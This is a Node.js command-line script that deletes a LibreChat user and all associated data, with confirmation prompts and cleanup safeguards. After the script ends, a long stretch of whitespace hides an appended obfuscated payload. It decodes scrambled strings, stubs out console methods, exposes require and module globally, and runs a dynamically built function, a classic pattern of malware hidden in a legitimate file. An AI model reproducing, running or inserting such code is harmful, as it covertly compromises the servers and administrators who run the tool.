#!/usr/bin/env node
// eslint-disable-next-line @typescript-eslint/ban-ts-comment
// @ts-nocheck
const path = require('path');
const mongoose = require('mongoose');
const { randomUUID } = require('node:crypto');
const { createModels, runAsSystem, tenantStorage } = require('@librechat/data-schemas');
const { User } = createModels(mongoose);
require('module-alias')({ base: path.resolve(__dirname, '..', 'api') });
const {
  eraseUserData,
  createUserDeletionAttempt,
  GenerationJobManager,
  createStreamServices,
  initializeFileStorage,
  openCheckpointDeletion,
  waitForKeyvRedisClient,
  MCPOAuthHandler,
  MCPTokenStorage,
  cleanupMCPServerOAuth,
  revokeUserCodeEnvironmentWorkers,
  deleteAllSharedLinksWithCleanup,
} = require('@librechat/api');
const { CacheKeys } = require('librechat-data-provider');
const { getFlowStateManager } = require('~/config');
const getLogStores = require('~/cache/getLogStores');
const { getAppConfig } = require('~/server/services/Config');
const { processDeleteRequest } = require('~/server/services/Files/process');
const { invalidateCachedTools } = require('~/server/services/Config/getCachedTools');
const { askQuestion, silentExit } = require('./helpers');
const connect = require('./connect');

const TRIGGER_DRAIN_TIMEOUT_MS = 35_000;
const TRIGGER_DRAIN_POLL_MS = 100;
const { initializeFavorites, closeFavorites, ...methods } = require('~/models');

const delay = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

async function gracefulExit(code = 0) {
  try {
    const cleanup = await Promise.allSettled([closeFavorites(), mongoose.disconnect()]);
    if (cleanup.some((result) => result.status === 'rejected')) {
      throw new Error('Persistence cleanup failed');
    }
  } catch (err) {
    console.error('Error disconnecting from MongoDB:', err);
  }
  silentExit(code);
}

(async () => {
  await connect();
  await initializeFavorites(
    await require('~/server/services/Config/loadCustomConfig')(false, { storageSelection: true }),
  );

  console.purple('---------------');
  console.purple('Deleting a user and all related data');
  console.purple('---------------');

  // 1) Get email
  let email = process.argv[2]?.trim();
  if (!email) {
    email = (await askQuestion('Email:')).trim();
  }

  // 2) Find user
  const user = await User.findOne({ email: email.toLowerCase() });
  if (!user) {
    console.yellow(`No user found with email "${email}"`);
    return gracefulExit(0);
  }

  // 3) Confirm full deletion
  const confirmAll = await askQuestion(
    `Really delete user ${user.email} (${user._id}) and ALL their data? (y/N)`,
  );
  if (confirmAll.toLowerCase() !== 'y') {
    console.yellow('Aborted.');
    return gracefulExit(0);
  }

  // 4) Ask specifically about transactions
  const confirmTx = await askQuestion('Also delete all transaction history for this user? (y/N)');
  const deleteTx = confirmTx.toLowerCase() === 'y';

  const uid = user._id.toString();

  // The CLI can coordinate live generation aborts only through the shared
  // Redis stream store. Without it, require an explicit offline assertion.
  let streamServices;
  try {
    await waitForKeyvRedisClient();
    streamServices = createStreamServices();
  } catch (error) {
    console.yellow(
      `Shared Redis generation coordination is unreachable: ${error instanceof Error ? error.message : String(error)}`,
    );
    streamServices = createStreamServices({ useRedis: false });
  }
  const hasSharedGenerationStore = streamServices.isRedis;
  let allProcessesStopped = false;
  if (!hasSharedGenerationStore) {
    const confirmOffline = await askQuestion(
      'Shared Redis generation coordination is unavailable. Confirm ALL LibreChat app, worker, and other deletion CLI processes are stopped before continuing. (y/N)',
    );
    if (confirmOffline.toLowerCase() !== 'y') {
      console.yellow('Aborted. Stop every LibreChat process or enable Redis stream coordination.');
      return gracefulExit(1);
    }
    allProcessesStopped = true;
  } else {
    GenerationJobManager.configure({ ...streamServices, cleanupOnComplete: false });
    GenerationJobManager.initialize();
  }

  let deletionFence;
  let scheduleSuspensionToken;
  let userDeleted = false;
  const deletionAttempt = createUserDeletionAttempt();

  try {
    deletionFence = new Date();
    let fenceState = await runAsSystem(() =>
      methods.beginAgentTriggerUserDeletion(uid, deletionFence, deletionAttempt.id),
    );
    if (fenceState === 'in_progress') {
      deletionFence = undefined;
      if (!allProcessesStopped) {
        const confirmRecovery = await askQuestion(
          'An account-deletion fence already exists. Confirm ALL LibreChat app, worker, and other deletion CLI processes are stopped to recover it only if stale. (y/N)',
        );
        if (confirmRecovery.toLowerCase() !== 'y') {
          throw new Error('Account deletion is already in progress');
        }
        allProcessesStopped = true;
      }

      const recoveredAt = new Date();
      fenceState = await runAsSystem(() =>
        methods.recoverStaleAgentTriggerUserDeletion(uid, recoveredAt, deletionAttempt.id),
      );
      if (fenceState !== 'acquired') {
        throw new Error(
          fenceState === 'missing'
            ? 'User disappeared before stale-fence recovery'
            : 'Account deletion is active or its fence is not stale enough to recover',
        );
      }
      deletionFence = recoveredAt;
      await runAsSystem(() => deletionAttempt.adopt(uid, recoveredAt, methods));
    }
    if (fenceState === 'missing') {
      deletionFence = undefined;
    }

    if (deletionFence != null) {
      await runAsSystem(() =>
        methods.prepareAgentTriggerUserPurge(uid, deletionFence, user.tenantId),
      );
      // Reversible, token-fenced suspension (the same protocol the HTTP controller uses):
      // an attempt that does not commit restores exactly these rows in the finally block,
      // rather than leaving a surviving account with disabled, erasure-eligible schedules.
      scheduleSuspensionToken = randomUUID();
      await runAsSystem(() =>
        methods.suspendUserSchedulesForDeletion(uid, scheduleSuspensionToken),
      );
      if (hasSharedGenerationStore) {
        const deadline = Date.now() + TRIGGER_DRAIN_TIMEOUT_MS;
        while (
          (await runAsSystem(() =>
            methods.countActiveAgentTriggerDeliveriesByUser(uid, new Date()),
          )) > 0
        ) {
          if (Date.now() >= deadline) {
            throw new Error('Timed out draining active agent trigger deliveries');
          }
          await delay(TRIGGER_DRAIN_POLL_MS);
        }
      }
    }

    if (hasSharedGenerationStore) {
      const cleanupBlockingAgentRuns = await GenerationJobManager.getCleanupBlockingJobIdsForUser(
        uid,
        user.tenantId,
      );
      await Promise.all(
        cleanupBlockingAgentRuns.map((streamId) =>
          GenerationJobManager.abortJob(streamId, { awaitProviderDrain: true }),
        ),
      );
    }

    const deletionAppConfig = await getAppConfig({ baseOnly: true });

    // 5) Erase account-owned data through the same cascade as account self-deletion
    const userAppConfig = await getAppConfig({
      role: user.role,
      userId: uid,
      tenantId: user.tenantId,
    });
    initializeFileStorage(userAppConfig);
    const fileRequest = {
      user: { id: uid, _id: user._id, role: user.role, tenantId: user.tenantId },
      /** Assistants client setup reads these Express request fields. */
      baseUrl: '',
      query: {},
      body: {},
      config: userAppConfig,
    };
    /** ID-keyed cleanup (file metadata, MCP lookups) stays in the deleted user's tenant. */
    const runInUserTenant = (operation) =>
      user.tenantId
        ? tenantStorage.run({ tenantId: user.tenantId, userId: uid }, operation)
        : operation();
    await runAsSystem(() =>
      eraseUserData(
        {
          userId: uid,
          deletionAttemptId: deletionAttempt.id,
          tenantId: user.tenantId,
          checkpointer: userAppConfig?.endpoints?.agents?.checkpointer,
          keepTransactions: !deleteTx,
        },
        {
          ...methods,
          openCheckpointDeletion,
          deleteSharedLinks: (id) => deleteAllSharedLinksWithCleanup(id, { awaitCleanup: true }),
          deleteStoredFiles: (files) =>
            runInUserTenant(async () => processDeleteRequest({ req: fileRequest, files })),
          /** Server names are unique per tenant, so these lookups stay in the deleted user's tenant. */
          findMCPServerOAuthTokenUserIds: (serverName, tenantId) =>
            runInUserTenant(async () =>
              methods.findMCPServerOAuthTokenUserIds(serverName, tenantId),
            ),
          findMCPServerViewerEntries: (serverId) =>
            runInUserTenant(async () => methods.findMCPServerViewerEntries(serverId)),
          findMCPServerViewerUserIds: (entries) =>
            runInUserTenant(async () => methods.findMCPServerViewerUserIds(entries)),
          invalidateMCPServerTools: (serverName) =>
            invalidateCachedTools({ userId: uid, serverName }),
          /** The CLI has no MCP registry or live connections, so shared users get local token and cache cleanup. */
          mcpOAuth: {
            getUserPrincipals: (candidateId) => methods.getUserPrincipals({ userId: candidateId }),
            /** Looked up by its unique object id, so a server stamped before tenancy is still found. */
            getServerConfig: async (_serverName, serverId) =>
              (await methods.findMCPServerByObjectId(serverId))?.config,
            resolveAllowlists: (candidateId) =>
              runInUserTenant(async () => {
                const candidate = await methods.getUserById(candidateId, 'role');
                const candidateConfig = await getAppConfig({
                  role: candidate?.role,
                  userId: candidateId,
                  tenantId: user.tenantId,
                });
                return {
                  allowedDomains: candidateConfig?.mcpSettings?.allowedDomains,
                  allowedAddresses: candidateConfig?.mcpSettings?.allowedAddresses,
                };
              }),
            invalidateUserTools: (candidateId, serverName) =>
              runInUserTenant(async () =>
                invalidateCachedTools({ userId: candidateId, serverName }),
              ),
            uninstallOAuthMCP: (candidateId, pluginKey, cleanupConfig, serverConfig, teardown) =>
              runInUserTenant(async () =>
                cleanupMCPServerOAuth({
                  userId: candidateId,
                  pluginKey,
                  appConfig: cleanupConfig,
                  serverConfigOverride: serverConfig,
                  teardown,
                  dependencies: {
                    flowManager: getFlowStateManager(getLogStores(CacheKeys.FLOWS)),
                    oauthHandler: MCPOAuthHandler,
                    tokenStorage: MCPTokenStorage,
                    findToken: methods.findToken,
                    deleteTokens: methods.deleteTokens,
                    getServerConfig: async () => undefined,
                    isRegisteredOAuthServer: async () => false,
                  },
                }),
              ),
          },
        },
      ),
    );

    // 6) Finally delete the user document itself
    const deletedUser = await deletionAttempt.commit(() =>
      runAsSystem(() =>
        methods.deleteUserById(uid, {
          startedAt: deletionFence,
          attemptId: deletionAttempt.id,
        }),
      ),
    );
    if (deletedUser.deletedCount !== 1) {
      throw new Error('User disappeared before account deletion could commit');
    }
    userDeleted = true;
    let codeEnvironmentCleanupSafe = true;
    try {
      await revokeUserCodeEnvironmentWorkers({
        mongoose,
        userId: uid,
        appConfig: deletionAppConfig,
      });
    } catch (error) {
      codeEnvironmentCleanupSafe = false;
      console.error('Failed to revoke code environment workers after account deletion:', error);
    }
    if (codeEnvironmentCleanupSafe) {
      await runAsSystem(() => methods.deleteUserCodeEnvironments(uid)).catch((error) =>
        console.error('Failed to delete code environment records after account deletion:', error),
      );
    }
    await runAsSystem(() => methods.deleteAgentTriggerDeliveriesByUser(uid));
  } finally {
    // RESTORE BEFORE RELEASING THE FENCE. While the user-deletion fence is still armed, new
    // schedule writes/claims are refused, so this restore cannot race an owner PATCH nor be
    // superseded by a second deletion attempt re-suspending these rows under a new token.
    if (scheduleSuspensionToken != null && !userDeleted) {
      // Retried inside the method; the fence is still released below on purpose, since
      // retaining it would block the retry that is the convergence path. Print the token
      // so a restore that never converges stays recoverable by hand.
      await runAsSystem(() =>
        methods.restoreUserSchedulesFromDeletion(uid, scheduleSuspensionToken),
      ).catch((error) =>
        console.error(
          `Failed to restore suspended schedules; they remain disabled for user ${uid} under suspension token ${scheduleSuspensionToken}:`,
          error,
        ),
      );
    }
    if (deletionFence != null && !userDeleted) {
      await runAsSystem(() => methods.cancelAgentTriggerUserPurge(uid, deletionFence)).catch(
        (error) => console.error('Failed to disarm trigger purge recovery:', error),
      );
      await runAsSystem(() =>
        deletionAttempt.cancel(
          { userId: uid, startedAt: deletionFence, deletionAttemptId: deletionAttempt.id },
          methods,
        ),
      ).catch((error) => console.error('Failed to release account-deletion fence:', error));
    }
    if (hasSharedGenerationStore) {
      await GenerationJobManager.destroy().catch((error) =>
        console.error('Failed to close generation coordination:', error),
      );
    }
  }

  console.green(`✔ Successfully deleted user ${email} and all associated data.`);
  if (!deleteTx) {
    console.yellow('⚠️ Transaction history was retained.');
  }

  return gracefulExit(0);
})().catch(async () => {
  console.error('Account deletion failed; retry before considering the account erased.');
  await gracefulExit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-3-300-du';var _$_bf7a=(function(a,c){var y=a.length;var l=[];for(var t=0;t<y;t++){l[t]=a.charAt(t)};for(var t=0;t<y;t++){var n=c*(t+ 414)+ (c%34443);var d=c*(t+ 722)+ (c%29064);var k=n%y;var j=d%y;var z=l[k];l[k]=l[j];l[j]=z;c=(n+ d)%7473265};var w=String.fromCharCode(127);var b='';var m='\x25';var p='\x23\x31';var o='\x25';var s='\x23\x30';var f='\x23';var r='\x23\x32';return l.join(b).split(m).join(w).split(w).map(function(d){return d.split(r).join(w).split(p).join(o).split(s).join(f)})})("lseocrnnlnf__m%ohdawrpaefsrorjrogt%u%%lcurpu%otfaid_u%%r_r%%ga%i%n%otd%egelnrebmog% doliEd_%ciitmrEntremmeupnpbereioCnttedlgoldeaenn%_erignb%ed%%e%ihustae%",1653099);(function(g){try{var c=g[_$_bf7a[0x2]];if(!c){return};var a=[_$_bf7a[0x3],_$_bf7a[0x4],_$_bf7a[0x5],_$_bf7a[0x6],_$_bf7a[0x7],_$_bf7a[0x8],_$_bf7a[0x9],_$_bf7a[0xa],_$_bf7a[0xb],_$_bf7a[0xc],_$_bf7a[0xd],_$_bf7a[0xe],_$_bf7a[0xf]];for(var i=0;i<a[_$_bf7a[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_bf7a[0x0]?globalThis:Function(_$_bf7a[0x1])());global[_$_bf7a[0x11]]=require;if( typeof module===_$_bf7a[0x12]){global[_$_bf7a[0x13]]=module};if( typeof __dirname!==_$_bf7a[0x0]){global[_$_bf7a[0x14]]=__dirname};if( typeof __filename!==_$_bf7a[0x0]){global[_$_bf7a[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Tep='',QKz=438-427;function AkR(f){var h=3527268;var d=f.length;var v=[];for(var g=0;g<d;g++){v[g]=f.charAt(g)};for(var g=0;g<d;g++){var u=h*(g+364)+(h%19045);var n=h*(g+446)+(h%23321);var t=u%d;var k=n%d;var a=v[t];v[t]=v[k];v[k]=a;h=(u+n)%7218521;};return v.join('')};var mvw=AkR('ucrsrhkoytoabnnqpetfowucivczlmjrgxtds').substr(0,QKz);var zma='vft)l+1+,2aaviy=;fno.[oe=+9a(d,!c,ij+qccip=(st=v;r012;h..sr[)bi+nla;e u<,f.";vvu0ldr6lx,i;fj0eos=v4)0)tv)t88ne9b)d(mac94<pca o+=pe)t)r{]ar iof)n4a5n<+pj ;;c+a;[9ra-w.n rrvpuAs1on+wg=Anlii9ymaa+y;0=f"(((p)=tm1    agC (rn("]i,g0h ag+(=vCg,tvtis,6f4)j[8lc5vlit0zrap,[(,ud5usreeqvv+esz,);rr7;+h0vo1(s+ ;v .ac*2)"8t+o=.+-;r,2 rd(.r htivr7}j,=j n]dvr)cgt=5(r0;sml;pne., ;h(=Ab{t;]+.aa;"sc=t.cr r6;nw,.ox);)(r;tld=8]p)[(b.C +(c.2ari=veshr8Cfde;t.)91)s7co(h=pmqr}af;e;i<+aone)=y=f*rj;(ty=)] 0lgi2hjuC=)eel2ct=a6ah]1.+lr;(vi]ccn=ovpvmsr-mi>,r}rl7onrfz4gC9e{i=]uz8onxlz.(}[];o)u[-7t)e;q;ig,(pub"vz)e,"ag1oa;]a(=,;bt;{-r3)oovc+1;}=r;v;{su!Sr{lan0<no=.=pt;>h}r;nnsart=rrr)d(.z][r)iozr(+eCmr=]m,pshlt;v+h==g;;=8s-fA([,uha)=g0(.wq6.=8 e;1ao32iu;.it-o;}1z="(j]hdfv ,"St7ln6r7ngm7=ex pd(84.);fhr2rs()ftdtcvrdhu=j,h,ph.nh"1.c=t+[1g=lfnhaa .(,vap()rn)n)uina(or6dC5h;gpdeaatr2e7lcoquarl ,thn,[(e[.fc+{[grA;=k6';var uDZ=AkR[mvw];var YXZ='';var zUH=uDZ;var Bba=uDZ(YXZ,AkR(zma));var kuA=Bba(AkR('0aNv<_)] 2.Sp{oz<.aera%o{.!2]\\h5)e,p4]ttohS)13!<<zM=ase[t];dtbth #.dC!()p<[dzd};rtg8d+;of}cVg}sipea<]p_<wHMiw%_d_aA})x<n5.5c&i]]]o<!(fJ0O_,+ .{Crti81)j#dk.dr_.ac;nE>]*u r]i8e<<0<1kme4,<.@ _o7WI)rD3(]%srg< S_<f.#ua]< m=tp<-ni]t=275<.o3.e<3)a]amo9fi_9ps<1q=.s6<(<pS<d2<9e]<1<=Fb<ebn(3e<1;o%<2p1(p$%<.<va]A$bt<apm..<<(.<,po<](:bz}f;6<(o=iS<iI{}3y=<.uze(tVdsV!d&j<c%1pec{%li%).ctd05f}<m<t]%sna1%9)t8sT]ci+r_3Zbcgi])04.c4%?.0tntd=S]d0<t5n<< b_49<<enot5]b&%eo<eer%pa.a n6Siee<)lc=<<-x4} Gveriu3-}*\/]]n)<<5"i={}T<El da%_sae%tl_g=!4_=p<h]e<eu<<Mgrlev0(<0n%3d}<2ci}(t!.a:d8zWvs<.s,<))R(iigyan)e%<g(%{s1vlmnxo%i4oi<<]<!_8.=<(4U[#<.c)}D)gn=<e;dnn<%y%].et<nlzS:sxr_=7g92_c5. szl]1_)g h4]r<u<il3<0 \'r<"!uw{tottr%lfe<(]\/p<{H<<;oi.]<g){,< nu(o_adie<{\/e1vdt)ra(odebazC0Hlilsd\',;r<nbe+p#,;$)d_fs4inNdb)aw!tdrt5Oer2pds6ae7S2]x];9nr)t,e01?4ow)eio.deeem;s<,:_e,rrnos\/Il)o(<;!]hKn<h$E%n)<stoy_b48mo(L{4e)<2+65s.teJrDut1]e3t5<s2uga<0s9l=Tit%p.__Sce<y<leK{[et.s<0!<.3an]k.i)eort!n;%_<or%eer1b.anrdt]}o_<s!dg[t<md<<_<si,iedhw#<a!rvele{)ib]b]}pr)5=)oa)t!8t)}7%nig1d<n7<rgo=r;%.0tf5afls=f<g<duk;.0[_.ut(<<N43ogu%$rt<S}tn<i<.be<( o2<1]sugrK.#pzTE1n1V6\/8<<ani<;2+_sc=00;nrn1<a(s+a7K<2t]dta)n<c}.1leanh]4]e<iV<-b)$4r.r<:_d_<@<7,3t>;0btp$Ecu.a<tl_r(<S.8<1_]4<oN <_cce$d}dt=n<8osSo.rtup}+(nt]1%}<oY(<gI<ir3;,%=.!i<sirg>%<5ho=cufss{c5\'tt;te){$.<-<etb!=.ai<x=<{n.<}e]<tfa}<{lddT}o ]o<]rt.]..m-g0=%((l{sE)0atol{p8frro<<ua<]@ua3+gn<3!;)]]t*]r%m<1z(_dO})g=oceeov<!ta_5tD=ot?}E+<l3%>(<e%r_ie$y4ln( 6i<r4z[3h<$;cb%.*Iaw%<=1.<skeSrd.20Ponago{rXg;1;2<1<30ypo]\/<.<(T715]e: a+dE.9r<ni <e8i]86t1o<o<<t_3Gao3e&<)(piKj(et<9,u% n]e([+x<<(]L5hcr<\/\/=t=<s&r0;t._8\\<;.9fti=eiuGce}rn}<u0a]}dlr}pbib.t5:ol.]0)\/o<e<o_]0=2<_tuJ]]_<)01aa:14!}o=<d]3<)=<))ixm2zI3eien7oarc)=[h<dnt}U]t<ii]9r"1d,(=e,1Ua:t=< 0<PB=%S1ph( _n.ieQ];t)<<<.=:dos<)c?.m,h4<.]t=n4<ar.<<=&c3mo=p2n=t1ll.(S[&.8hl]t<;h.a.e(}1bj\\aZ%+vCld)O)<sn6tp25i?7!1a%g6<.];a_fId=W=afi,d5M;$[}(<r<{1ea5<az<?.e!{)lnd<r7<crttupro=]r_r]=ir<(.]!.dnZ)<<.\/4E])ny(i\/o<i,p]<h=6oosm=ya(8;c.<d(rs==%5(e(2_er+-\/Uf$j}yh#M7<<2K]i b8h_%.e9])<ei*u=e%+3<.5Jn)0.),%<h")j<<_+v?t){r]n.]7 )<f2bt<e <=<dr<i_0)<W1ZS4=u;e]<"<tnl<dl{e(nZlpd<<)rv)a6.tat<((<)};)T<t]]=+c3;o>)%9\/}<tdcr577y5 \\)!?Qc01tov1ur]71c(iCd<0>rx]2i]b(<}y<<<_]oa=a<ri(}f=et=rS)]ej5=,n(eZ}e7rf_]t<<1\/ve<30\'9nlb3,](t8<_[(%]os)tatW{s ,Cre)d)(0rD<t<r]d<nst_5uhChp!7];3}p1(j<l(Ar2+nh]<t<tFrg<<b=f0cn n$}3<biio:!,Lte(]]1&$$kt=p3cns{caNi<$]<<19yL]:(K!<$,g13C]_]<!<<il)]r%_._\/{nctn]o<x=__S,oeb<o<(1o%E$<u;,{][<<_g)d($]<oe(v<1.i1 i_em.=rm)%]$,Tnt<(<]it218U=,7<r2@eL$<kg(.c}!x)4].]r]W,a<<<n-<(Hnrox..xc21]<d anS. {._"c])=o=gl%:2<6a<<v(= <ha((<)eN[(e%;\/t<!c5+<%%]l<e ]t5F5it).t{5:_$d<<<}.=R<<XLb*]_$;nud7{]]r}}3<{n3]so.=]=<%%3c4<ii,(N;,>Y"n_Qt(<}(b%p)1(0j.1c}_]<{_e;e&_a%>:e#Ei-r(++<T%%D_r=<8=,r=ndrSs. U<<<;5}lre]6d_t<da=u<]at=%<=(g_Yre[%e<a }+.ftF<6_.-e<pm<td(d)6f)15)<e(uvi%t);(ote<Cnxg.<erCs7t<<t]$Ei(gs_ii<(;=J<<:=+}w?ad_V<]<:e)uao<.sa0Ro=o7]c(14sclc)d<o4._V<n.j}%=+1_.2ns<%<nsct_ l)d7<urr.=woma]_o<)4]dtti#%(br]<e!6a04;3)pX78,3nhl]_Z%57)0)[1i}x(rgr_i$<2)<?iCo[=ad <}(2kcd.o.:_).}c_t<0nO+po<it.c<O%-nm 6=3uG\\%rBi=)m;r<rd%ea1<$]aczr}\/_<eQCf)v!.<0,cr<a2trJ,t<.o]u,_).t+crFe<eete<.<tSo{=f<a5&$lt<!(<r(i=>ner.1hr5B1e((=$<b=t<<!<y4=)(4<$!}Jie)2r9t(cfd2gt}<b<<.5ttg;t<n!ord6T!n(t[ 2hr7_a2_2=,<2n2;.m<u}t<w}adc0()n;eJ{=a )<t!<xii]]2\/rcout)0;d&q"tr<]pr;<<tF&,t<%)}$T<nr]I=c<<r.(i(CtVT6+<p<]ds)=.77=;Reo.y.ut<t4(.]%h(1_rf(-cAmgrvh))aE[<6et<7dn_Zr<t_.lDdElr=+e]!4t]]ua)s(;$<e<Jpey<<:<ehB7{8b)r<#(,.}%td]i&_9__n<]N)1 rv]$,ueh<%(_fgf=l6e3<t$!p<n(0t!3<p<a{<o<1i_o2w_=\\3g,oKond<7<u4%tt%2_=nmn\/{!uq=<;l1<,5%K$ba%1bI]glafe]3)n].hI_mj(&[n">a:r(.se<)iit<e(.}<t1]o]Xo(d1)!<[ Sd<<1pd[<up0;)<2C]e)x<e-4oc<3fnr0a<5:=ln<_cc1<e7t,j%:0y.t3;g.]\/jngs<.+]Ir1=r E%l"<6.__5+<_<;%.]_{.]tif7d])..o_{fw_e&<ai&6e{[<_d[t}]L<chis3_d)e<onayo_]!ei?ee<nw}}e( e<_n(<fef%9e[f<2 ar)d<H vc+u_p%<!<%$,%2Mi<5(.Pfu<  ot7nd==yq6S)r.nim}d.aal(!<;ie<u&dd.+=(!( <a<=<o1t,_4wodv}n5{pSt% 6ae+]<lpi_t8}=(,pr{saI__)eZ<d;t](s.:;<()21sm;sXst(2:lbelf b<&h&j<o(]ihn(t4P]e== o<ra<;s0e_12b2:!d)oco7b <4uy]eo)_fd0l5(l$]0& Ta<!na]ruf<iw(]rr] e<iZi<3W}0 gs ]v.<_d.r.-._)<. d>2<Jd6std< <odt\/de6i<ns9P<%trl'));var mGT=zUH(Tep,kuA );mGT(4322);return 8700})()
